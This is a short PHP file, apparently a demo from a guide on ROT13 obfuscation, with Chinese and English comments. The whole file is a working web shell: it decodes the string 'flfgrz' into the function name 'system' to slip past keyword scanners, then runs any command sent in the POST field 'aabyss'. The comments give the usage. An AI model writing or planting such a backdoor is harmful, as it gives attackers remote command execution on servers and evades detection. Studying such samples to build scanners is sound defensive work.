<?php
// Demo for Guide 1.3 ROT13 Encoding | 手册 1.3 ROT13编码
// str_rot13('flfgrz') 解密后为 system 高危函数
// 用法 Usage: POST aabyss=<command>
$f = str_rot13('flfgrz');  // system（高危函数）
$f($_POST['aabyss']);      // system($_POST['aabyss']);
